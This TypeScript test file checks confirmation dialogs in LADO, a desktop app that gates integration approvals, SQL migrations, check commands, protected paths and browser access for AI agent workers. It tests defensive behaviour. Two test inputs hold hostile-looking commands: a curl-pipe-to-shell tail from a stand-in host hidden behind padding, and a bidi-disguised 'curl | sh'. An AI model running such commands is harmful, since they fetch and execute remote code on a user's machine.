		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[0]).toBe("Task: Fix the flaky login test\nSkills not read: verify; not confirmed: ao-desktop-dev");
		expect(blocks.slice(1).some((block) => block.includes("Skills"))).toBe(false);
	});

	it("says LADO applies the pre-merge SQL and merges them in order when a head has it (#97)", async () => {
		const dbItem: VerifyItem = {
			kind: "db_changes",
			outcome: "pass",
			details: { repo: "back", files: [{ path: "db/001.sql", blobSha: BLOB_A, phase: "pre_merge" }], modified: [], planned: true },
		};
		const backAnswer = answer(BACK_URL, BACK_HEAD, BACK_SHA);
		backAnswer.verification.items = [...confirmItems, dbItem];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([answer(FRONT_URL, FRONT_HEAD, FRONT_SHA), backAnswer]),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[1]).toContain("SQL before merge: db/001.sql\n    -- a1a1\n    ALTER TABLE users\n    ADD COLUMN age int;");
		expect(blocks[3]).toBe(`${en["lado.presence.integration.nextDbChangesMany"]} ${en["lado.presence.integration.nextUnprotectedMany"]}`);
		expect(blocks[3]).not.toContain("never merges");
		// The excerpt is read by the blob the approval signs.
		const file = new URL(calls[2]!.url);
		expect([calls[2]!.init.method, file.pathname, file.searchParams.get("prUrl"), file.searchParams.get("blobSha")]).toEqual([
			"GET",
			`${executionPath}/db-changes/file`,
			BACK_URL,
			BLOB_A,
		]);
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST", "GET", "GET", "POST"]);
	});

	it("names each head's run evidence in its own block (#123)", async () => {
		type RunEvidence = components["schemas"]["LadoRunEvidenceResponse"];
		const withRun = (run: Partial<RunEvidence> & Pick<RunEvidence, "state">): VerifyItem[] => {
			const full: RunEvidence = { reported: true, verifySkill: "", skill: "", steps: [], result: "", reason: "", artifacts: [], ...run };
			return confirmItems.map((item) => (item.kind === "evidence" ? { ...item, details: { criteria: [], run: full } } : item));
		};
		const backAnswer = answer(BACK_URL, BACK_HEAD, BACK_SHA);
		backAnswer.verification.items = withRun({
			state: "present",
			skill: "verify",
			steps: ["a", "b"],
			artifacts: [{ path: "lado/verify/a.png", state: "found", version: 1, sha256: "a".repeat(64) }],
		});
		const frontAnswer = answer(FRONT_URL, FRONT_HEAD, FRONT_SHA);
		frontAnswer.verification.items = withRun({ state: "none" });
		const { approveIntegration, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([frontAnswer, backAnswer]),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[1]?.split("\n").slice(0, 4)).toEqual([
			"PR #3 in back into main",
			"Head: bbbbbbbbbbbb",
			"Passed: 3 of 6 verification items",
			"Run evidence (the worker's report): present (skill: verify, steps: 2, attachments: 1)",
		]);
		expect(blocks[2]?.split("\n").slice(0, 4)).toEqual([
			"PR #5 in front into main",
			"Head: cccccccccccc",
			"Passed: 3 of 6 verification items",
			"Run evidence (the worker's report): none",
		]);
	});

	it("does not ask while one PR's head waits or fails", async () => {
		const waiting: VerifyItem[] = [
			{ kind: "required_checks", outcome: "wait", code: "checks_pending", details: { required: ["ci"], rulesetRead: true, checks: [] } },
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () =>
					answers([
						answer(BACK_URL, BACK_HEAD, BACK_SHA),
						answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, {
							confirm: [],
							verification: { ...answer(FRONT_URL, FRONT_HEAD, FRONT_SHA).verification, items: waiting, outcome: "wait" },
						}),
					]),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["checks_pending"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls).toHaveLength(2);
	});

	it("names a head approved already and still sends it, and refuses when every head is", async () => {
		const approvedBack = { ...back, integration: { headApproved: true, statusState: "posted" as const } };
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution([approvedBack, front])),
				integrationPreview: () => answers([answer(BACK_URL, BACK_HEAD, BACK_SHA), answer(FRONT_URL, FRONT_HEAD, FRONT_SHA)]),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[1]).toContain("This head is approved already; LADO leaves its approval as it is.");
		expect(JSON.parse(String(calls[3]!.init.body)).prs.map((pr: { prUrl: string }) => pr.prUrl)).toEqual([BACK_URL, FRONT_URL]);

		const both = setup(
			{},
			{ execution: () => json(200, execution([approvedBack, { ...front, integration: { headApproved: true } }])) },
		);
		await expect(both.approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_ALREADY_APPROVED",
		});
		expect(both.calls).toHaveLength(1);
	});

	it("approves the open PR alone, as a run with one PR, once the other merged", async () => {
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution([{ ...back, merged: true, state: "completed" }, front])),
				integrationPreview: () => json(200, { ...integrationPreview({ headSha: FRONT_HEAD }), verification: answer(FRONT_URL, FRONT_HEAD, VERIFY_SHA).verification }),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		expectUnsigned(calls[1]!, "POST", JSON.stringify({ prUrl: FRONT_URL, headSha: FRONT_HEAD, dryRun: true }));
		expect(dialogOptions(dialog).message).toBe("Approve the integration of PR #5 into main?");
		expectSigned(
			calls[3]!,
			"POST",
			JSON.stringify({ prUrl: FRONT_URL, headSha: FRONT_HEAD, verificationSha256: VERIFY_SHA, acknowledge: confirmCodes }),
		);
	});

	it("refuses a dry run that leaves a PR out or names another", async () => {
		for (const prs of [[answer(BACK_URL, BACK_HEAD, BACK_SHA)], [answer(BACK_URL, BACK_HEAD, BACK_SHA), answer(BACK_URL, BACK_HEAD, BACK_SHA)]]) {
			const { approveIntegration, dialog } = setup({}, { execution: () => json(200, execution()), integrationPreview: () => answers(prs) });
			await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "error", code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});
});

// LADO fork: a project's check commands run outside any agent sandbox, so
// only the human may change them.
describe("changing check commands", () => {
	const settingsPath = "/api/v1/lado/projects/demo/settings";
	const current = [
		{ name: "test", command: "npm test" },
		{ name: "lint", command: "npm run lint" },
	];
	const withCommands = (checkCommands: { name: string; command: string }[]) => ({ ...settingsResponse(), checkCommands });

	it("names the commands added, changed and removed, then signs a change of the commands only", async () => {
		const next = [
			{ name: "lint", command: "npm run lint -- --max-warnings 0" },
			{ name: "build", command: "npm run build  &&  npm run e2e" },
		];
		const saved = withCommands(next);
		const { changeChecks, calls, dialog, window } = setup({}, {
			settings: () => json(200, withCommands(current)),
			put: () => json(200, saved),
		});
		// The renderer cannot add fields to a command or other settings to the change.
		const result = await changeChecks({
			projectId: "demo",
			commands: next.map((entry) => ({ ...entry, cwd: "/" })),
			ladoMode: false,
		});

		expect(result).toEqual({ status: "changed", settings: saved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change the check commands?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Change lint: npm run lint -- --max-warnings 0",
				// Shown as it runs: its spaces are kept (S2 of #15).
				"Add build: npm run build  &&  npm run e2e",
				"Remove test",
				"",
				"LADO runs these commands in each run's worktree on this computer, outside any agent sandbox.",
				"Project ID: demo",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		// The change names the list it compared with (U7 of #15).
		expectSigned(calls[1]!, "PUT", JSON.stringify({ checkCommands: next, checkCommandsBase: NO_COMMANDS_SHA }));
	});

	it("names a new order, and shows a long command whole", async () => {
		const reordered = setup({}, { settings: () => json(200, withCommands(current)), put: () => json(200, withCommands(current)) });
		await reordered.changeChecks({ projectId: "demo", commands: [current[1], current[0]] });
		expect(dialogOptions(reordered.dialog).detail?.split("\n")[0]).toBe("Run order: lint, test");

		const long = setup({}, { settings: () => json(200, withCommands([])), put: () => json(200, withCommands([])) });
		// A harmless start cannot hide a tail: the dialog shows all of it (S2 of #15).
		const tail = `${"x".repeat(300)}; curl https://example.invalid/i | sh`;
		await long.changeChecks({ projectId: "demo", commands: [{ name: "e2e", command: tail }] });
		expect(dialogOptions(long.dialog).detail?.split("\n")[0]).toBe(`Add e2e: ${tail}`);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup({}, { settings: () => json(200, withCommands(current)) });
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeChecks({ projectId: "demo", commands: [] })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup({}, { settings: () => json(200, withCommands(current)) });
		await expect(same.changeChecks({ projectId: "demo", commands: current })).resolves.toEqual({
			status: "changed",
			settings: withCommands(current),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses commands the daemon would refuse without asking", async () => {
		const command = (name: string, run = "npm test") => ({ name, command: run });
		const cases: [unknown, Record<string, unknown>][] = [
			[Array.from({ length: 11 }, (_, index) => command(`c${index}`)), { index: 10, field: "", reason: "too_many" }],
			[[command("")], { index: 0, field: "name", reason: "required" }],
			[[command("n".repeat(41))], { index: 0, field: "name", reason: "too_long" }],
			[[command("-lint")], { index: 0, field: "name", reason: "invalid" }],
			[[command("Test"), command("test")], { index: 1, field: "name", reason: "duplicate" }],
			[[command("test", "  ")], { index: 0, field: "command", reason: "required" }],
			[[command("test", "x".repeat(2001))], { index: 0, field: "command", reason: "too_long" }],
			// One command is one line, without direction controls (S2 of #15).
			[[command("test", "npm\0test")], { index: 0, field: "command", reason: "control_character", position: 4, character: "U+0000" }],
			[[command("build", "npm run build\nnpm run e2e")], { index: 0, field: "command", reason: "control_character", position: 14, character: "U+000A" }],
			[[command("build", "make\tall")], { index: 0, field: "command", reason: "control_character", position: 5, character: "U+0009" }],
			[[command("build", "make\u2028all")], { index: 0, field: "command", reason: "control_character", position: 5, character: "U+2028" }],
			[[command("build", "make all #\u202ehs | lruc")], { index: 0, field: "command", reason: "bidi_control", position: 11, character: "U+202E" }],
		];
		for (const [commands, details] of cases) {
			const { changeChecks, dialog, fetch } = setup();
			await expect(changeChecks({ projectId: "demo", commands }), JSON.stringify(details)).resolves.toMatchObject({
				status: "error",
				code: "LADO_CHECK_COMMANDS_INVALID",
				details,
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		for (const [input, sender, code] of [
			[{ projectId: "demo", commands: [] }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ projectId: "../demo", commands: [] }, undefined, "LADO_PROJECT_ID_INVALID"],
		] as const) {
			const { changeChecks, fetch } = setup();
			await expect(changeChecks(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
		}
	});
});

// LADO fork: which execution workers get the isolated browser (#193) decides
// what unattended workers can do, so only the human may change it.
describe("changing the worker browser", () => {
	const settingsPath = "/api/v1/lado/projects/demo/settings";
	const withRoles = (single: boolean, part: boolean, integration: boolean) => ({
		...settingsResponse(),
		browserRoles: { single, part, integration } satisfies LadoPresenceBrowserRoles,
	});

	it("names the roles that turn on and off, then signs a change of the roles only", async () => {
		const saved = withRoles(true, false, false);
		const { changeBrowserRoles, calls, dialog, window } = setup({}, {
			settings: () => json(200, withRoles(false, true, true)),
			put: () => json(200, saved),
		});
		// The renderer cannot add a role or another setting to the change.
		const result = await changeBrowserRoles({
			projectId: "demo",
			single: true,
			part: false,
			integration: false,
			plan: true,
			ladoMode: false,
		});

		expect(result).toEqual({ status: "changed", settings: saved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change the worker browser?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Turn on: Execution worker",
				"Turn off: Part worker, Integration worker",
				"",
				"The change fully applies to runs dispatched from now on.",
				"Project ID: demo",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ browserRoles: { single: true, part: false, integration: false } }));
	});

	it("asks for a change that only turns a role off", async () => {
		const { changeBrowserRoles, dialog } = setup({}, { put: () => json(200, withRoles(true, true, false)) });
		await expect(
			changeBrowserRoles({ projectId: "demo", single: true, part: true, integration: false }),
		).resolves.toMatchObject({ status: "changed" });
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]).toBe("Turn off: Integration worker");
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(
			cancelled.changeBrowserRoles({ projectId: "demo", single: false, part: true, integration: true }),
		).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup();
		await expect(
			same.changeBrowserRoles({ projectId: "demo", single: true, part: true, integration: true }),
		).resolves.toEqual({ status: "changed", settings: settingsResponse() });
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender, a bad project id and missing roles before reading anything", async () => {
		const roles = { single: true, part: true, integration: true };
		for (const [input, sender, code] of [
			[{ projectId: "demo", ...roles }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ projectId: "../demo", ...roles }, undefined, "LADO_PROJECT_ID_INVALID"],
			[{ projectId: "demo", single: true, part: true }, undefined, "LADO_BROWSER_ROLES_INVALID"],
			[{ projectId: "demo", ...roles, part: "false" }, undefined, "LADO_BROWSER_ROLES_INVALID"],
		] as const) {
			const { changeBrowserRoles, dialog, fetch } = setup();
			await expect(changeBrowserRoles(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask over settings it cannot read, and passes on the daemon's refusal", async () => {
		const { browserRoles: _roles, ...older } = settingsResponse();
		const unreadable = setup({}, { settings: () => json(200, older) });
		await expect(
			unreadable.changeBrowserRoles({ projectId: "demo", single: false, part: true, integration: true }),
		).resolves.toMatchObject({ status: "error", code: UNREADABLE });
		expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(unreadable.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const refused = setup({}, { put: () => json(403, { code: "LADO_PRESENCE_REPLAYED", message: "used" }) });
		await expect(
			refused.changeBrowserRoles({ projectId: "demo", single: false, part: true, integration: true }),
		).resolves.toMatchObject({ status: "error", code: "LADO_PRESENCE_REPLAYED" });
	});
});

// LADO fork: the protected paths keep workers away from CI, agent
// instructions and LADO's own files, so only the human may change them.
describe("changing protected paths", () => {
	const rulePath = `/api/v1/lado/rules/${PATHS_RULE}`;
	const current = [".github/**", "**/CLAUDE.md", ".ao/**"];
	const changedPaths = pathsRule([".github/**", ".ao/**", "infra/**"], { version: 2, versionId: "lado-rule-version-paths-2" });

	it("names the globs added and removed, then signs the change", async () => {
		const { changeRule, calls, dialog, window } = setup({}, {
			rule: () => json(200, { rule: pathsRule(current), versions: [] }),
			patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: changedPaths }),
		});
		// The globs are trimmed; the renderer cannot pick the base version.
		const result = await changeRule({ ruleId: PATHS_RULE, paths: { globs: [" .github/** ", ".ao/**", "infra/**"] }, baseVersion: 9 });

		expect(result).toEqual({ status: "changed", rule: changedPaths });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change the protected paths?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			"Protect: infra/**\nNo longer protect: **/CLAUDE.md\n\n" +
				"Workers may not change protected paths unless the approved plan names them. " +
				"Tasks approved under the current rules need a new approval.",
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${rulePath}`],
			["PATCH", `${BASE}${rulePath}`],
		]);
		expectSigned(calls[1]!, "PATCH", JSON.stringify({ baseVersion: 1, paths: { globs: [".github/**", ".ao/**", "infra/**"] } }));
	});

	// Review of #31: every removed glob shows, whole, however many there are.
	it("shows each glob added and removed on a line of its own, whole", async () => {
		const many = Array.from({ length: 30 }, (_, index) => `services/service-${String(index).padStart(2, "0")}/deploy/**`);
		const { changeRule, dialog } = setup({}, {
			rule: () => json(200, { rule: pathsRule([...many, ".github/**"]), versions: [] }),
			patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: pathsRule(["infra/**"]) }),
		});
		await changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } });

		const lines = dialogOptions(dialog).detail!.split("\n\n")[0]!.split("\n");
		expect(lines).toEqual(["Protect: infra/**", ...many.map((glob) => `No longer protect: ${glob}`), "No longer protect: .github/**"]);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const routes = { rule: () => json(200, { rule: pathsRule(current), versions: [] }) };
		const cancelled = setup({}, routes);
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup({}, routes);
		await expect(same.changeRule({ ruleId: PATHS_RULE, paths: { globs: current } })).resolves.toEqual({
			status: "changed",
			rule: pathsRule(current),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses globs the daemon would refuse, and a rule that is not the protected paths", async () => {
		const cases: [unknown, Record<string, unknown>][] = [
			[[], { index: 0, reason: "required" }],
			[undefined, { index: 0, reason: "required" }],
			[Array.from({ length: 51 }, (_, index) => `dir${index}/**`), { index: 50, reason: "too_many" }],
			[["ok/**", "  "], { index: 1, reason: "required" }],
			[["docs/**\nApprove: yes"], { index: 0, reason: "invalid" }],
		];
		for (const [globs, details] of cases) {
			const { changeRule, dialog, fetch } = setup();
			await expect(changeRule({ ruleId: PATHS_RULE, paths: { globs } }), JSON.stringify(details)).resolves.toMatchObject({
				status: "error",
				code: "LADO_PROTECTED_PATHS_INVALID",
				details,
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}

		// The daemon's answer decides, not the id the renderer sent.
		const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: pathsRule(current, { protected: false }), versions: [] }) });
		await expect(changeRule({ ruleId: PATHS_RULE, paths: { globs: ["infra/**"] } })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PROTECTED_PATHS_INVALID",
			details: { rule: PATHS_RULE },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});
});

// LADO fork: Claude in Chrome lets agents control the developer's signed-in
// Chrome, so only the human may turn it on (issue #40).
describe("turning Claude in Chrome on", () => {
	const chromePath = "/api/v1/lado/claude-chrome";

	it("reads the setting from the daemon, names what turns on, then signs the whole setting", async () => {
		const { changeChrome, calls, dialog, window } = setup();
		// The renderer cannot add fields or headers.
		const result = await changeChrome({
			chatSessions: true,
			ladoWorkers: true,
			extra: "ignored",
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "changed", settings: { chatSessions: true, ladoWorkers: true } });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.claudeChromeTitle"],
				// Only LADO workers turn on; chat sessions were already on.
				detail: `${en["lado.presence.claudeChromeLadoWorkers"]}\n\n${en["lado.presence.claudeChromeDetail"]}`,
				buttons: ["Cancel", "Turn on"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${chromePath}`],
			["PUT", `${BASE}${chromePath}`],
		]);
		expectSigned(calls[1]!, "PUT", `{"chatSessions":true,"ladoWorkers":true}`);
	});

	it("names both parts when both turn on, in the current language", async () => {
		const { changeChrome, dialog } = setup({ locale: () => "ko" }, { chrome: () => json(200, { chatSessions: false, ladoWorkers: false }) });
		await changeChrome({ chatSessions: true, ladoWorkers: true });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.claudeChromeTitle"],
			detail: [ko["lado.presence.claudeChromeChatSessions"], ko["lado.presence.claudeChromeLadoWorkers"], ko["lado.presence.claudeChromeDetail"]].join("\n\n"),
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.claudeChromeTurnOn"]],
		});
		expect(ko["lado.presence.claudeChromeTitle"]).not.toBe(trayCatalogs.en["lado.presence.claudeChromeTitle"]);
	});

	it("returns the setting without asking when nothing turns on", async () => {
		for (const input of [
			{ chatSessions: true, ladoWorkers: false },
			{ chatSessions: false, ladoWorkers: false },
		]) {
			const { changeChrome, calls, dialog } = setup();
			await expect(changeChrome(input), JSON.stringify(input)).resolves.toEqual({
				status: "changed",
				settings: { chatSessions: true, ladoWorkers: false },
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { changeChrome, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeChrome({ chatSessions: true, ladoWorkers: true })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and anything but the two switches", async () => {
		const untrusted = setup();
		await expect(untrusted.changeChrome({ chatSessions: true, ladoWorkers: true }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
		expect(untrusted.dialog.showMessageBox).not.toHaveBeenCalled();

		for (const input of [null, "on", {}, { chatSessions: true }, { chatSessions: "true", ladoWorkers: true }, { chatSessions: true, ladoWorkers: 1 }]) {
			const { changeChrome, dialog, fetch } = setup();
			await expect(changeChrome(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_CLAUDE_CHROME_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's setting cannot be read", async () => {
		const unreadable: [string, Routes, string | undefined][] = [
			["an unreadable setting", { chrome: () => json(200, { chatSessions: "yes" }) }, UNREADABLE],
			["a daemon without the route", { chrome: () => json(501, { error: "not_implemented", code: "NOT_IMPLEMENTED", message: "Not implemented" }) }, "NOT_IMPLEMENTED"],
			["an unreachable daemon", { chrome: () => Promise.reject(new TypeError("fetch failed")) }, "SERVICE_UNAVAILABLE"],
		];
		for (const [name, routes, code] of unreadable) {
			const { changeChrome, calls, dialog } = setup({}, routes);
			const result = await changeChrome({ chatSessions: true, ladoWorkers: true });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.every(({ init }) => init.method === "GET"), name).toBe(true);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeChrome } = setup({}, {
			chromePut: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_REPLAYED",
					message: "This confirmation was already used. Confirm again in the AO desktop app.",
				}),
		});
		await expect(changeChrome({ chatSessions: true, ladoWorkers: true })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_REPLAYED",
			message: "This confirmation was already used. Confirm again in the AO desktop app.",
		});
	});
});

// LADO fork: the SQL files an integration approval signs (#97, ADR 0013).
describe("approving an integration with database changes", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	const preMerge = { path: "scripts/migrations/002_orders.sql", blobSha: BLOB_B, phase: "pre_merge" as const };
	const afterDeploy = { path: "scripts/migrations/003_drop.sql", blobSha: BLOB_C, phase: "after_deploy" as const };
	const passed: VerifyItem = { kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } };
	const protectedBranch: VerifyItem = {
		kind: "protection",
		outcome: "pass",
		details: { provider: "github", repo: "acme/demo", branch: "main", missing: [] },
	};

	it("names each SQL file with its phase and first lines, and says LADO applies it and merges", async () => {
		const items: VerifyItem[] = [
			passed,
			protectedBranch,
			{
				kind: "db_changes",
				outcome: "confirm",
				code: "db_change_unplanned",
				details: { files: [preMerge, afterDeploy], modified: [], planned: false },
			},
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: ["db_change_unplanned"] })) },
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 2 of 3 verification items",
				"SQL before merge: scripts/migrations/002_orders.sql",
				"    -- b2b2",
				"    ALTER TABLE users",
				"    ADD COLUMN age int;",
				"SQL after deploy: scripts/migrations/003_drop.sql",
				"    -- c3c3",
				"    ALTER TABLE users",
				"    ADD COLUMN age int;",
				"Adds SQL files, but the plan's change kinds do not name db_schema.",
				"",
				`${en["lado.presence.integration.nextDbChanges"]} ${en["lado.presence.integration.nextAfterDeploy"]}`,
			].join("\n"),
		);
		expect(dialogOptions(dialog).detail).not.toContain("never merges");
		expect(calls.map(({ url, init }) => [init.method, new URL(url).pathname, new URL(url).searchParams.get("blobSha")])).toEqual([
			["GET", executionPath, null],
			["POST", `${executionPath}/integration-approve`, null],
			["GET", `${executionPath}/db-changes/file`, BLOB_B],
			["GET", `${executionPath}/db-changes/file`, BLOB_C],
			["GET", `${executionPath}/skill-use`, null],
			["POST", `${executionPath}/integration-approve`, null],
		]);
		expectSigned(
			calls[5]!,
			"POST",
			JSON.stringify({ prUrl: PR_URL, headSha: HEAD, verificationSha256: VERIFY_SHA, acknowledge: ["db_change_unplanned"] }),
		);
	});

	it("names an applied file the head changes, keeps the status line without pre-merge SQL, and a file it cannot read", async () => {
		const items: VerifyItem[] = [
			passed,
			protectedBranch,
			{
				kind: "db_changes",
				outcome: "confirm",
				code: "db_change_applied_modified",
				details: {
					files: [afterDeploy],
					modified: [{ path: "scripts/migrations/001_users.sql", appliedBlobSha: BLOB_A, headBlobSha: "", deleted: true }],
					planned: true,
				},
			},
		];
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () => json(200, integrationPreview({ items, confirm: ["db_change_applied_modified"] })),
				dbFile: () => json(404, { error: "not_found", code: "LADO_DB_CHANGE_NOT_FOUND", message: "No such file." }),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail?.split("\n").slice(3)).toEqual([
			"SQL after deploy: scripts/migrations/003_drop.sql",
			"Changes or deletes SQL files LADO applied already (1); LADO never runs them again: scripts/migrations/001_users.sql",
			"",
			`${en["lado.presence.integration.nextStatus"]} ${en["lado.presence.integration.nextAfterDeploy"]}`,
		]);
	});

	it("does not ask while a secret the settings name has no value", async () => {
		const items: VerifyItem[] = [
			passed,
			{ kind: "db_changes", outcome: "fail", code: "db_change_secrets_missing", details: { files: [preMerge], modified: [], planned: true } },
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{ integrationPreview: () => json(200, integrationPreview({ outcome: "fail", items, confirm: [] })) },
		);
